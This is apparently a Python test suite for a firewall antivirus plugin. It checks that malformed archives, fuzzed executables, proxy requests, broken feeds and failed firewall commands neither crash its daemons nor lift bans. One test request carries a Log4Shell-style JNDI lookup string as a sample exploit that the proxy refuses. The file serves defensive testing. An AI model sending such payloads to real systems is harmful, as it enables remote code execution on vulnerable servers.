"""Hostile files, web proxy requests, feeds and commands must not stop a daemon or undo a block.

Offline: no services, no live malware. The one "virus" is a scanner that always says yes.
"""

from __future__ import annotations

import errno
import io
import json
import random
import socket
import sys
import tempfile
import threading
import unittest
from pathlib import Path
from types import SimpleNamespace
from unittest.mock import patch
import zipfile

REPO_ROOT = Path(__file__).resolve().parent.parent
SCRIPTS = REPO_ROOT / "opnsense-plugin" / "src" / "opnsense" / "scripts" / "OPNsense" / "Karamazov"
TEMPLATES = REPO_ROOT / "opnsense-plugin" / "src" / "opnsense" / "service" / "templates" / "OPNsense" / "Karamazov"
for _d in (REPO_ROOT / "daemon" / "karamazov-avd", REPO_ROOT / "daemon" / "karamazov-enforcer", SCRIPTS):
    if str(_d) not in sys.path:
        sys.path.insert(0, str(_d))

import icap_server  # noqa: E402
import scanner as avscanner  # noqa: E402
import update_feeds  # noqa: E402
from file_heuristics import analyze_bytes  # noqa: E402
from karamazov_enforcer import KaramazovEnforcer  # noqa: E402

SERVER, CLIENT = "203.0.113.50", "192.0.2.20"


def _zip(name: str = "readme.txt", data: bytes = b"hello") -> bytearray:
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as zf:
        zf.writestr(name, data)
    return bytearray(out.getvalue())


def _zip_with_impossible_version() -> bytes:
    raw = _zip()
    raw[raw.index(b"PK\x01\x02") + 6] = 0xFF  # "version needed to extract" in the central directory
    return bytes(raw)


class _AlwaysMalicious:
    clamd_client = None

    def prepare(self) -> None:
        pass

    def refresh_lists(self) -> None:
        pass

    def clamd_connections(self) -> list[object]:
        return []

    def scan_bytes(self, _data: bytes, **_kw: object) -> avscanner.ScanVerdict:
        return avscanner.ScanVerdict(malicious=True, stage="clamav", signature="Test", score=100,
                                     sha256="cd" * 32, details={})


class _Crashing:
    def scan_bytes(self, data: bytes, **_kw: object) -> avscanner.ScanVerdict:
        if data == b"crash":
            raise RuntimeError("parser bug")
        return _AlwaysMalicious().scan_bytes(data)


class _FullDisk:
    def quarantine_bytes(self, *_a: object, **_kw: object) -> dict[str, object]:
        raise OSError("no space left on device")


class TestHostileFiles(unittest.TestCase):
    def test_a_zip_no_program_can_open_is_suspicious_and_does_not_raise(self) -> None:
        report = analyze_bytes(_zip_with_impossible_version(), filename="a.zip")
        self.assertIn("archive_built_to_be_unreadable", report.reasons)
        self.assertGreaterEqual(report.score, 40)

    def test_an_ordinary_zip_stays_clean(self) -> None:
        report = analyze_bytes(bytes(_zip()), filename="a.zip")
        self.assertEqual(report.score, 0, report.reasons)

    def test_an_unreadable_zip_inside_a_zip_is_found(self) -> None:
        report = analyze_bytes(bytes(_zip("inner.zip", _zip_with_impossible_version())), filename="a.zip")
        self.assertIn("archive_built_to_be_unreadable", report.reasons)

    def test_damaged_files_never_raise(self) -> None:
        rnd = random.Random(1510)
        samples = [
            _zip("word/vbaProject.bin", b"x" * 300), bytearray(b"MZ" + bytes(58) + b"\x40\0\0\0PE\0\0" + bytes(400)),
            bytearray(b"\x7fELF\x02\x01\x01" + bytes(500)), bytearray(b"\x1f\x8b\x08" + bytes(200)),
            bytearray(b"%PDF-1.7\n/OpenAction /JS (x)\n%%EOF"), _zip("in.zip", bytes(_zip("a.exe", b"MZ" * 90))),
        ]
        for _ in range(4000):
            buf = bytearray(rnd.choice(samples))
            for _ in range(rnd.randint(1, 8)):
                buf[rnd.randrange(len(buf))] = rnd.choice((0, 1, 0x7F, 0x80, 0xFF, rnd.randrange(256)))
            if rnd.random() < 0.3:
                del buf[rnd.randrange(len(buf)):]
            report = analyze_bytes(bytes(buf), filename="sample.bin")
            self.assertTrue(0 <= report.score <= 100)

    def _watch(self, files: dict[str, bytes], **kw: object) -> tuple[avscanner.FilestoreWatcher, list, list[str]]:
        with tempfile.TemporaryDirectory() as tmp:
            for name, data in files.items():
                (Path(tmp) / name).write_bytes(data)
                (Path(tmp) / f"{name}.meta").write_text(json.dumps({"src_ip": SERVER, "dst_ip": CLIENT}))
            watcher = avscanner.FilestoreWatcher(filestore_dir=tmp, **kw)  # type: ignore[arg-type]
            verdicts = watcher.scan_once()
            return watcher, verdicts, [p.name for p in Path(tmp).iterdir()]

    def test_one_file_that_breaks_a_parser_does_not_stop_the_others(self) -> None:
        with self.assertLogs("karamazov-avd", "ERROR"):
            watcher, verdicts, left = self._watch({"a": b"crash", "b": b"bad"}, scanner=_Crashing())
        self.assertEqual((watcher.file_errors, len(verdicts)), (1, 1))
        self.assertEqual(left, [], "a file that cannot be scanned must not be tried forever")

    def test_a_full_disk_does_not_stop_the_block(self) -> None:
        sent: list[dict] = []
        with self.assertLogs("karamazov-avd", "ERROR"):
            self._watch({"a": b"bad"}, scanner=_AlwaysMalicious(), quarantine=_FullDisk(), enforcer_sender=sent.append)
        self.assertEqual([c["action"] for c in sent], ["kill_state", "ban"])


class TestFileScanningHonoursMonitorMode(unittest.TestCase):
    def test_only_the_exact_word_enforce_allows_blocking(self) -> None:
        self.assertTrue(avscanner.enforcing({"mode": "enforce"}))
        for cfg in ({}, {"mode": "monitor"}, {"mode": None}, {"mode": "enforce-all"}, {"mode": 1}):
            self.assertFalse(avscanner.enforcing(cfg), cfg)

    def test_the_template_passes_the_mode_on(self) -> None:
        text = (TEMPLATES / "karamazov-avd.json").read_text(encoding="utf-8")
        self.assertIn('"mode": "{{ OPNsense.Karamazov.general.mode|default(\'monitor\') }}"', text)

    def _daemon_commands(self, mode: str) -> list[dict]:
        sent: list[dict] = []
        with tempfile.TemporaryDirectory() as tmp:
            spool = Path(tmp) / "spool"
            spool.mkdir()
            (spool / "f").write_bytes(b"bad")
            (spool / "f.meta").write_text(json.dumps({"src_ip": SERVER, "dst_ip": CLIENT}))
            cfg = Path(tmp) / "avd.json"
            cfg.write_text(json.dumps({"mode": mode, "filestore_dir": str(spool), "quarantine_dir": f"{tmp}/q"}))
            with patch.object(avscanner, "build_scanner_from_config", lambda _c: _AlwaysMalicious()), \
                    patch.object(avscanner, "default_enforcer_sender", sent.append), \
                    patch.object(avscanner, "default_verdict_sender", lambda _e: False):
                self.assertEqual(avscanner.main(["--config", str(cfg), "--once"]), 0)
            self.assertTrue(any((Path(tmp) / "q").rglob("*")), "the file must be quarantined in every mode")
        return sent

    def test_the_daemon_sends_no_command_in_monitor(self) -> None:
        self.assertEqual(self._daemon_commands("monitor"), [])
        self.assertEqual([c["action"] for c in self._daemon_commands("enforce")], ["kill_state", "ban"])

    def _proxy(self, block: bool, **kw: object) -> tuple[icap_server.KaramazovICAPServer, list[dict]]:
        sent: list[dict] = []
        server = icap_server.KaramazovICAPServer(port=0, enforcer_sender=sent.append, block=block, **kw)  # type: ignore[arg-type]
        self.addCleanup(server.shutdown)
        return server, sent

    @staticmethod
    def _answer(server: icap_server.KaramazovICAPServer, msg: object, download: bool = True) -> bytes:
        refusal = server._judge_respmod(msg) if download else server._judge_reqmod(msg)
        return refusal or server._pass(msg, "res-hdr" if download else "req-hdr", msg.res_hdr if download else msg.req_hdr)

    def test_a_caller_that_is_gone_does_not_end_the_proxy_scanner(self) -> None:
        server, _ = self._proxy(True)
        real, tries = server._sock, []

        class Failing:
            def accept(self) -> object:
                tries.append(1)
                if len(tries) < 3:
                    raise OSError(errno.ECONNABORTED if len(tries) == 1 else errno.EMFILE, "test")
                return real.accept()

            def close(self) -> None:
                real.close()

        port = server.server_port
        server._sock = Failing()  # type: ignore[assignment]
        with self.assertLogs("karamazov-avd.icap", "WARNING"):
            threading.Thread(target=server.serve_forever, daemon=True).start()
            with socket.create_connection(("127.0.0.1", port), timeout=5) as conn:
                conn.sendall(b"OPTIONS icap://x/a ICAP/1.0\r\n\r\n")
                self.assertTrue(conn.recv(100).startswith(b"ICAP/1.0 200"))

    def _message(self, allow: str = "204", request: bytes = b"GET /a.exe HTTP/1.1\r\nHost: a.example\r\n\r\n") -> object:
        return icap_server._ICAPMessage(
            method="RESPMOD", uri="/", version="ICAP/1.0", headers={"x-client-ip": CLIENT, "allow": allow},
            req_hdr=request, res_hdr=b"HTTP/1.1 200 OK\r\n\r\n", body=b"bad", body_kind="res-body")

    def test_the_web_proxy_lets_a_bad_download_through_in_monitor(self) -> None:
        server, sent = self._proxy(False, scanner=_AlwaysMalicious())
        with self.assertLogs("karamazov-avd.icap", "WARNING") as log:
            self.assertTrue(self._answer(server, self._message()).startswith(b"ICAP/1.0 204"))
            echoed = self._answer(server, self._message(allow=""))
        self.assertIn(b"HTTP/1.1 200 OK", echoed)
        self.assertIn(b"bad", echoed)
        self.assertEqual(sent, [])
        self.assertIn("would have blocked", log.output[0])

    def test_the_web_proxy_blocks_it_in_enforce(self) -> None:
        server, sent = self._proxy(True, scanner=_AlwaysMalicious())
        self.assertIn(b"403 Forbidden", self._answer(server, self._message()))
        self.assertEqual(sent, [{"action": "kill_state", "ip": CLIENT}])

    def test_exploit_requests_follow_the_mode_too(self) -> None:
        attack = self._message(request=b"GET /?q=${jndi:ldap://a.example/x} HTTP/1.1\r\nHost: a.example\r\n\r\n")
        server, sent = self._proxy(False)
        with self.assertLogs("karamazov-avd.icap", "WARNING"):
            self.assertTrue(self._answer(server, attack, download=False).startswith(b"ICAP/1.0 204"))
        self.assertEqual(sent, [])
        server, sent = self._proxy(True)
        self.assertIn(b"403 Forbidden", self._answer(server, attack, download=False))
        self.assertEqual(sent, [])  # a page can make its visitor's browser send such a request: refused, but nobody is cut off


class TestFailedCommandKeepsTheEarlierBan(unittest.TestCase):
    def test_a_repeat_that_fails_does_not_lift_the_block(self) -> None:
        calls: list[list[str]] = []
        failing = [False]

        def runner(argv: list[str]) -> SimpleNamespace:
            calls.append(argv)
            bad = failing[0] and "-k" in argv
            return SimpleNamespace(returncode=1 if bad else 0, stdout="", stderr="busy" if bad else "")

        with tempfile.TemporaryDirectory() as tmp:
            conf = Path(tmp) / "protected-nets.conf"
            conf.write_text("192.0.2.0/30\n", encoding="utf-8")
            enforcer = KaramazovEnforcer(protected_nets_path=conf, cmd_runner=runner, time_fn=lambda: 1000.0)
            self.assertTrue(enforcer.ban(SERVER, ttl=900)["ok"])
            failing[0] = True
            calls.clear()
            self.assertFalse(enforcer.ban(SERVER, ttl=900)["ok"])
            self.assertFalse([c for c in calls if "delete" in c], "the running ban must stay in the firewall")
            calls.clear()
            self.assertFalse(enforcer.ban("203.0.113.51", ttl=900)["ok"])
            self.assertTrue([c for c in calls if "delete" in c], "a first ban that fails is still undone")

    def test_deeply_nested_json_is_an_error_and_not_a_crash(self) -> None:
        enforcer = KaramazovEnforcer(cmd_runner=lambda _a: SimpleNamespace(returncode=0, stdout="", stderr=""))
        text = "[" * 60000 + "]" * 60000
        self.assertFalse(enforcer.handle_line(text)["ok"])


class TestFeedDownloads(unittest.TestCase):
    def test_a_server_that_trickles_is_given_up_on(self) -> None:
        clock = [0.0]

        class Resp:
            headers: dict[str, str] = {}

            def read1(self, _n: int) -> bytes:
                clock[0] += 19.0  # just under the socket timeout, every time
                return b"a"

            def __enter__(self) -> "Resp":
                return self

            def __exit__(self, *_a: object) -> None:
                return None

        opener = SimpleNamespace(open=lambda _req, timeout=0.0: Resp())
        with patch("update_feeds.urllib.request.build_opener", return_value=opener), \
                patch("update_feeds.time.monotonic", lambda: clock[0]), \
                self.assertRaisesRegex(update_feeds.FeedDownloadError, "took longer"):
            update_feeds.default_https_fetcher("https://feeds.example.org/x", 1 << 20,
                                               dns_resolver=lambda _h: ["203.0.113.10"])
        self.assertLess(clock[0], update_feeds.MAX_DOWNLOAD_SEC + 40)

    def test_one_feed_that_breaks_a_parser_does_not_stop_the_others(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            manifest = root / "m.json"
            manifest.write_text(json.dumps({"feeds": [
                {"id": name, "target": "pf_blocklist", "format": "cidr_txt", "enabled": True,
                 "url": f"https://feeds.example.org/{name}.txt"} for name in ("broken", "good")]}), encoding="utf-8")
            conf = root / "protected.conf"
            conf.write_text("192.0.2.0/30\n", encoding="utf-8")

            def fetcher(url: str, max_bytes: int, **_kw: object) -> bytes:
                if "broken" in url:
                    raise RuntimeError("unexpected")
                return b"203.0.113.88\n"

            res = update_feeds.FeedUpdater(
                manifest_path=manifest, feeds_dir=root / "feeds", staging_root=root / "staging",
                suricata_rules_dir=root / "rules", protected_nets_path=conf, fetcher=fetcher,
                cmd_runner=lambda _a: SimpleNamespace(returncode=0, stdout="", stderr=""),
                dns_resolver=lambda _h: ["203.0.113.10"], enforcer_notifier=lambda: {"ok": True},
            ).run(reload_suricata=False)
            self.assertIn("broken", res.failed_feeds)
            self.assertNotIn("good", res.failed_feeds)
            self.assertTrue(any("203.0.113.88" in p.read_text(errors="replace")
                                for p in (root / "feeds").rglob("*") if p.is_file()))


if __name__ == "__main__":
    unittest.main()
